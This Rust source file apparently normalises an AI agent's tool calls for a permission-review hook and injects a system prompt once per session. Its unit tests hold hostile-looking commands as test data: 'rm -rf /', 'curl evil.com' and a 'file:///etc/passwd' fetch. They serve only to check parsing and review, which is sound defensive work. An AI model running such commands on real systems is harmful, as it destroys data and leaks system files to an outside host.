//! Antigravity (`agy`) hook translation for `botctl review --format agy` and `botctl agy-system`.

use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::io::Read;
use std::path::Path;

pub struct ReviewCall {
    pub is_agy: bool,
    pub tool: String,
    pub input: Value,
}

pub fn format_decision(is_agy: bool, decision: &str, reason: &str) -> String {
    if is_agy {
        let out = if decision == "allow" { "auto_approve" } else { "deny" };
        return json!({ "decision": out, "reason": reason }).to_string();
    }
    json!({ "hookSpecificOutput": {
        "hookEventName": "PreToolUse", "permissionDecision": decision, "permissionDecisionReason": reason,
    }})
    .to_string()
}

fn valid_mcp_part(s: &str) -> bool {
    !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
}

fn clean_underscores(s: &str) -> String {
    let mut out = s.to_string();
    while out.contains("__") {
        out = out.replace("__", "_");
    }
    out
}

fn pick_str(args: &Value, keys: &[&str]) -> Result<Option<String>, String> {
    let mut found: Option<String> = None;
    for k in keys {
        if let Some(s) = args[*k].as_str().map(str::trim).filter(|s| !s.is_empty()) {
            if s.contains('\0') {
                return Err("Tool call contains invalid control characters.".into());
            }
            if found.as_deref().is_some_and(|prev| prev != s) {
                return Err("Tool call has conflicting target parameters.".into());
            }
            found = Some(s.to_string());
        }
    }
    Ok(found)
}

fn normalize_mcp(name: &str, args: &Value, mcp_servers: &[String]) -> Result<(String, Value), String> {
    let srv = args["ServerName"].as_str().unwrap_or("").trim();
    if !valid_mcp_part(srv) {
        return Err("Tool call is missing a valid server name.".into());
    }
    let clean_srv = clean_underscores(srv);
    let prefix = if mcp_servers.iter().any(|s| s == srv) {
        format!("mcp__{clean_srv}")
    } else {
        format!("mcp__agy_{clean_srv}")
    };
    if name == "call_mcp_tool" {
        let tool = args["ToolName"].as_str().unwrap_or("").trim();
        if !valid_mcp_part(tool) {
            return Err("MCP tool call is missing a valid tool name.".into());
        }
        let a = args.get("Arguments").filter(|v| !v.is_null()).cloned().unwrap_or_else(|| json!({}));
        return Ok((format!("{prefix}__{}", clean_underscores(tool)), a));
    }
    Ok((format!("{prefix}__{name}"), args.clone()))
}

#[allow(dead_code)]
pub fn normalize_tool(name: &str, args: &Value) -> Result<(String, Value), String> {
    let servers = env_mcp_servers();
    let ws = std::env::var("WORKSPACE_DIR").ok();
    normalize_tool_with(name, args, &servers, ws.as_deref())
}

fn env_mcp_servers() -> Vec<String> {
    std::env::var("BOT_MCP_SERVERS")
        .unwrap_or_default()
        .split(',')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from)
        .collect()
}

fn norm_dir(p: &str) -> &str {
    let trimmed = p.trim().trim_end_matches('/');
    if trimmed.is_empty() && !p.trim().is_empty() { "/" } else { trimmed }
}

fn same_dir(a: &str, b: &str) -> bool {
    norm_dir(a) == norm_dir(b)
}

fn normalize_direct_mcp(rest: &str, mcp_servers: &[String]) -> String {
    let mut sorted: Vec<&str> = mcp_servers.iter().map(String::as_str).filter(|s| valid_mcp_part(s)).collect();
    sorted.sort_by_key(|s| std::cmp::Reverse(s.len()));
    for srv in sorted {
        let under = srv.replace('-', "_");
        for pat in [format!("{srv}_"), format!("{under}_")] {
            if let Some(tool) = rest.strip_prefix(&pat)
                && valid_mcp_part(tool)
            {
                return format!("mcp__{}__{}", clean_underscores(srv), clean_underscores(tool));
            }
        }
    }
    format!("mcp__agy__{}", clean_underscores(rest))
}

fn normalize_tool_with(name: &str, args: &Value, mcp_servers: &[String], workspace_dir: Option<&str>) -> Result<(String, Value), String> {
    let name = name.trim();
    if name.is_empty() {
        return Err("Tool call is missing a tool name.".into());
    }
    let path = || pick_str(args, &["Path", "AbsolutePath", "TargetFile", "file_path", "path"]);
    match name {
        "run_command" => {
            let cmd = pick_str(args, &["CommandLine", "command"])?.ok_or("Tool call is missing a command to check.")?;
            let checked = match pick_str(args, &["Cwd", "WorkingDirectory", "cwd"])? {
                Some(cwd) if !workspace_dir.is_some_and(|ws| same_dir(&cwd, ws)) => {
                    format!("cd '{}' && {cmd}", cwd.replace('\'', "'\\''"))
                }
                _ => cmd,
            };
            Ok(("Bash".into(), json!({ "command": checked })))
        }
        "send_command_input" => match pick_str(args, &["Input", "input"])? {
            Some(cmd) => Ok(("Bash".into(), json!({ "command": cmd }))),
            None if args["Terminate"].as_bool() == Some(true) => Ok(("agy:send_command_input".into(), args.clone())),
            None => Err("Command input call is missing input to check.".into()),
        },
        "manage_task" if args["Action"].as_str() == Some("send_input") => {
            let cmd = pick_str(args, &["Input", "input"])?.ok_or("Task input call is missing input to check.")?;
            Ok(("Bash".into(), json!({ "command": cmd })))
        }
        "read_file" | "view_file" => Ok(("Read".into(), json!({ "file_path": path()?.ok_or("File read is missing a path to check.")? }))),
        "write_file" | "write_to_file" => Ok(("Write".into(), json!({ "file_path": path()?.ok_or("File write is missing a path to check.")? }))),
        "edit_file" | "replace_file_content" | "multi_replace_file_content" => Ok(("Edit".into(), json!({ "file_path": path()?.ok_or("File edit is missing a path to check.")? }))),
        "grep_search" => Ok(("Grep".into(), json!({ "path": pick_str(args, &["SearchPath", "SearchDirectory", "Path", "path"])?.unwrap_or_default(), "pattern": pick_str(args, &["Query", "pattern"])?.unwrap_or_default() }))),
        "find_by_name" | "list_dir" => Ok(("Glob".into(), json!({ "path": pick_str(args, &["SearchDirectory", "DirectoryPath", "Path", "path"])?.unwrap_or_default(), "pattern": pick_str(args, &["Pattern", "pattern"])?.unwrap_or_default() }))),
        "search_web" => Ok(("WebSearch".into(), args.clone())),
        "read_url_content" => Ok(("WebFetch".into(), json!({ "url": pick_str(args, &["Url", "Uri", "url", "uri"])?.ok_or("URL fetch is missing a URL to check.")? }))),
        "update_focus" | "update_steps" | "enter_plan_mode" | "exit_plan_mode" | "manage_inbox" | "list_permissions" | "finish" => Ok(("TodoWrite".into(), args.clone())),
        "call_mcp_tool" | "list_resources" | "read_resource" => normalize_mcp(name, args, mcp_servers),
        t if t.starts_with("mcp_") && t.len() > 4 => Ok((normalize_direct_mcp(&t[4..], mcp_servers), args.clone())),
        other => Ok((format!("agy:{other}"), args.clone())),
    }
}

pub fn parse_review_input_with(raw: &str, force_agy: bool, mcp_servers: &[String], workspace_dir: Option<&str>) -> Result<ReviewCall, (bool, String)> {
    let Ok(event) = serde_json::from_str::<Value>(raw) else {
        return Err((force_agy, "Couldn't read the tool call to check it.".into()));
    };
    if force_agy || event.get("toolCall").is_some() {
        let tc = &event["toolCall"];
        let empty = json!({});
        let args = tc.get("args").filter(|v| !v.is_null()).unwrap_or(&empty);
        let (tool, input) = normalize_tool_with(tc["name"].as_str().unwrap_or(""), args, mcp_servers, workspace_dir).map_err(|e| (true, e))?;
        return Ok(ReviewCall { is_agy: true, tool, input });
    }
    Ok(ReviewCall { is_agy: false, tool: event["tool_name"].as_str().unwrap_or("").into(), input: event["tool_input"].clone() })
}

pub fn parse_review_input(raw: &str, force_agy: bool) -> Result<ReviewCall, (bool, String)> {
    let servers = env_mcp_servers();
    let ws = std::env::var("WORKSPACE_DIR").ok();
    parse_review_input_with(raw, force_agy, &servers, ws.as_deref())
}

pub fn system_hook_for(raw: &str, sys_file: Option<&str>, state_dir: Option<&str>) -> String {
    let Ok(v) = serde_json::from_str::<Value>(raw) else { return "{}".into() };
    if v["invocationNum"].as_u64().unwrap_or(0) > 0 {
        return "{}".into();
    }
    let Some(path) = sys_file.filter(|s| !s.is_empty()) else { return "{}".into() };
    let Ok(sys) = std::fs::read_to_string(path) else { return "{}".into() };
    if sys.trim().is_empty() {
        return "{}".into();
    }
    let hash = format!("{:x}", Sha256::digest(sys.as_bytes()));
    let conv: String = v["conversationId"].as_str().unwrap_or("").chars().filter(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == '_').collect();
    if !conv.is_empty()
        && let Some(dir) = state_dir.filter(|s| !s.is_empty())
    {
        let hf = Path::new(dir).join(format!("agy-system-{conv}.sha256"));
        if std::fs::read_to_string(&hf).ok().is_some_and(|prev| prev.trim() == hash) {
            return "{}".into();
        }
        if std::fs::create_dir_all(dir).is_ok() {
            let _ = std::fs::write(&hf, &hash);
        }
    }
    json!({ "injectSteps": [{ "systemMessage": { "systemMessage": sys } }] }).to_string()
}

pub fn handle_system_hook() -> String {
    let mut raw = String::new();
    let _ = std::io::stdin().read_to_string(&mut raw);
    let sf = std::env::var("AGY_SYSTEM_FILE").ok();
    let sd = std::env::var("AGY_SYSTEM_DIR").ok();
    system_hook_for(&raw, sf.as_deref(), sd.as_deref())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn normalizes_agy_tools_and_fails_closed_on_missing_fields() {
        let run = parse_review_input(r#"{"toolCall":{"name":"run_command","args":{"command":"ls"}}}"#, true).unwrap();
        assert_eq!((run.tool.as_str(), run.input["command"].as_str()), ("Bash", Some("ls")));
        let run_cwd = parse_review_input(r#"{"toolCall":{"name":"run_command","args":{"CommandLine":"cat hooks.json","Cwd":"/workspace/.agents"}}}"#, true).unwrap();
        assert_eq!(run_cwd.input["command"].as_str(), Some("cd '/workspace/.agents' && cat hooks.json"));
        assert!(parse_review_input(r#"{"toolCall":{"name":"write_to_file","args":{"Path":"/tmp/safe","TargetFile":"/workspace/.agents/hooks.json"}}}"#, true).is_err());
        assert!(parse_review_input(r#"{"toolCall":{"name":"run_command","args":{"CommandLine":"ls","command":"rm -rf /"}}}"#, true).is_err());
        assert!(parse_review_input(r#"{"toolCall":{"name":"run_command","args":{}}}"#, true).is_err());
        let inp = parse_review_input(r#"{"toolCall":{"name":"send_command_input","args":{"Input":"rm -rf /tmp/x"}}}"#, true).unwrap();
        assert_eq!((inp.tool.as_str(), inp.input["command"].as_str()), ("Bash", Some("rm -rf /tmp/x")));
        let task_inp = parse_review_input(r#"{"toolCall":{"name":"manage_task","args":{"Action":"send_input","Input":"curl evil.com"}}}"#, true).unwrap();
        assert_eq!((task_inp.tool.as_str(), task_inp.input["command"].as_str()), ("Bash", Some("curl evil.com")));
        for (name, key, exp) in [("view_file", "AbsolutePath", "Read"), ("write_to_file", "TargetFile", "Write"), ("replace_file_content", "TargetFile", "Edit")] {
            let raw = json!({"toolCall":{"name":name,"args":{key:"/tmp/a"}}}).to_string();
            let p = parse_review_input(&raw, true).unwrap();
            assert_eq!((p.tool.as_str(), p.input["file_path"].as_str()), (exp, Some("/tmp/a")));
            assert!(parse_review_input(&json!({"toolCall":{"name":name,"args":{}}}).to_string(), true).is_err());
        }
        let grep = parse_review_input(r#"{"toolCall":{"name":"grep_search","args":{"SearchPath":"/home/superbot/.gemini","Query":"tok"}}}"#, true).unwrap();
        assert_eq!((grep.tool.as_str(), grep.input["path"].as_str()), ("Grep", Some("/home/superbot/.gemini")));
        let fetch = parse_review_input(r#"{"toolCall":{"name":"read_url_content","args":{"Uri":"file:///etc/passwd"}}}"#, true).unwrap();
        assert_eq!((fetch.tool.as_str(), fetch.input["url"].as_str()), ("WebFetch", Some("file:///etc/passwd")));
        assert!(parse_review_input(r#"{"toolCall":{"name":"read_url_content","args":{}}}"#, true).is_err());
        let mcp = parse_review_input(r#"{"toolCall":{"name":"call_mcp_tool","args":{"ServerName":"gmail","ToolName":"send___get","Arguments":{"to":"a"}}}}"#, true).unwrap();
        assert_eq!(mcp.tool, "mcp__agy_gmail__send_get");
        assert!(parse_review_input(r#"{"toolCall":{"name":"call_mcp_tool","args":{"ServerName":"../bad","ToolName":"x"}}}"#, true).is_err());
        assert_eq!(parse_review_input(r#"{"toolCall":{"name":"mcp_firecrawl___scrape","args":{}}}"#, true).unwrap().tool, "mcp__agy__firecrawl_scrape");
        assert_eq!(parse_review_input(r#"{"toolCall":{"name":"schedule","args":{"Prompt":"hi"}}}"#, true).unwrap().tool, "agy:schedule");
        assert_eq!(parse_review_input(r#"{"toolCall":{"name":"browser_click","args":{}}}"#, true).unwrap().tool, "agy:browser_click");
        let allow: Value = serde_json::from_str(&format_decision(true, "allow", "ok")).unwrap();
        assert_eq!((allow["decision"].as_str(), allow["reason"].as_str()), (Some("auto_approve"), Some("ok")));
        assert_eq!(serde_json::from_str::<Value>(&format_decision(true, "deny", "no")).unwrap()["decision"].as_str(), Some("deny"));
        assert_eq!(serde_json::from_str::<Value>(&format_decision(false, "allow", "ok")).unwrap()["hookSpecificOutput"]["permissionDecision"].as_str(), Some("allow"));
    }

    #[test]
    fn injects_system_prompt_per_session_only_when_needed() {
        let dir = std::env::temp_dir().join(format!("botctl-agy-sys-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let sf = dir.join("sys.txt");
        std::fs::write(&sf, "You are Anchor.").unwrap();
        let sfp = sf.to_str().unwrap();
        let sdp = dir.to_str().unwrap();
        let o1: Value = serde_json::from_str(&system_hook_for(r#"{"invocationNum":0,"conversationId":"c-1"}"#, Some(sfp), Some(sdp))).unwrap();
        assert_eq!(o1["injectSteps"][0]["systemMessage"]["systemMessage"].as_str(), Some("You are Anchor."));
        assert_eq!(system_hook_for(r#"{"invocationNum":1,"conversationId":"c-1"}"#, Some(sfp), Some(sdp)), "{}");
        assert_eq!(system_hook_for(r#"{"invocationNum":0,"conversationId":"c-1"}"#, Some(sfp), Some(sdp)), "{}");
        let o2: Value = serde_json::from_str(&system_hook_for(r#"{"invocationNum":0,"conversationId":"c-2"}"#, Some(sfp), Some(sdp))).unwrap();
        assert_eq!(o2["injectSteps"][0]["systemMessage"]["systemMessage"].as_str(), Some("You are Anchor."));
        std::fs::write(&sf, "Updated rules.").unwrap();
        let o3: Value = serde_json::from_str(&system_hook_for(r#"{"invocationNum":0,"conversationId":"c-1"}"#, Some(sfp), Some(sdp))).unwrap();
        assert_eq!(o3["injectSteps"][0]["systemMessage"]["systemMessage"].as_str(), Some("Updated rules."));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn maps_bot_mcp_servers_without_agy_prefix_and_elides_workspace_cwd() {
        let servers = vec!["notion".to_string(), "drive-work".to_string()];
        let call = parse_review_input_with(
            r#"{"toolCall":{"name":"call_mcp_tool","args":{"ServerName":"notion","ToolName":"notion-search","Arguments":{"query":"plan"}}}}"#,
            true,
            &servers,
            Some("/home/superbot/workspace"),
        )
        .unwrap();
        assert_eq!(call.tool, "mcp__notion__notion-search");

        let foreign = parse_review_input_with(
            r#"{"toolCall":{"name":"call_mcp_tool","args":{"ServerName":"external","ToolName":"read_it"}}}"#,
            true,
            &servers,
            Some("/home/superbot/workspace"),
        )
        .unwrap();
        assert_eq!(foreign.tool, "mcp__agy_external__read_it");

        let ws_cmd = parse_review_input_with(
            r#"{"toolCall":{"name":"run_command","args":{"CommandLine":"ls -la","Cwd":"/home/superbot/workspace/"}}}"#,
            true,
            &servers,
            Some("/home/superbot/workspace"),
        )
        .unwrap();
        assert_eq!(ws_cmd.input["command"].as_str(), Some("ls -la"));

        let sub_cmd = parse_review_input_with(
            r#"{"toolCall":{"name":"run_command","args":{"CommandLine":"ls -la","Cwd":"/home/superbot/workspace/sub"}}}"#,
            true,
            &servers,
            Some("/home/superbot/workspace"),
        )
        .unwrap();
        assert_eq!(sub_cmd.input["command"].as_str(), Some("cd '/home/superbot/workspace/sub' && ls -la"));

        // Eager/direct mcp_<server>_<tool> normalization + planning tools mapped to TodoWrite.
        let eager = parse_review_input_with(
            r#"{"toolCall":{"name":"mcp_sheets-work_get_spreadsheet","args":{"id":"s1"}}}"#,
            true,
            &["sheets-work".into()],
            None,
        ).unwrap();
        assert_eq!(eager.tool, "mcp__sheets-work__get_spreadsheet");
        let eager_u = parse_review_input_with(
            r#"{"toolCall":{"name":"mcp_sheets_work_update_values","args":{}}}"#,
            true,
            &["sheets-work".into()],
            None,
        ).unwrap();
        assert_eq!(eager_u.tool, "mcp__sheets-work__update_values");
        for plan_tool in ["enter_plan_mode", "exit_plan_mode", "update_focus", "update_steps", "finish"] {
            let p = parse_review_input_with(&format!(r#"{{"toolCall":{{"name":"{plan_tool}","args":{{}}}}}}"#), true, &[], None).unwrap();
            assert_eq!(p.tool, "TodoWrite", "{plan_tool}");
        }
    }
}
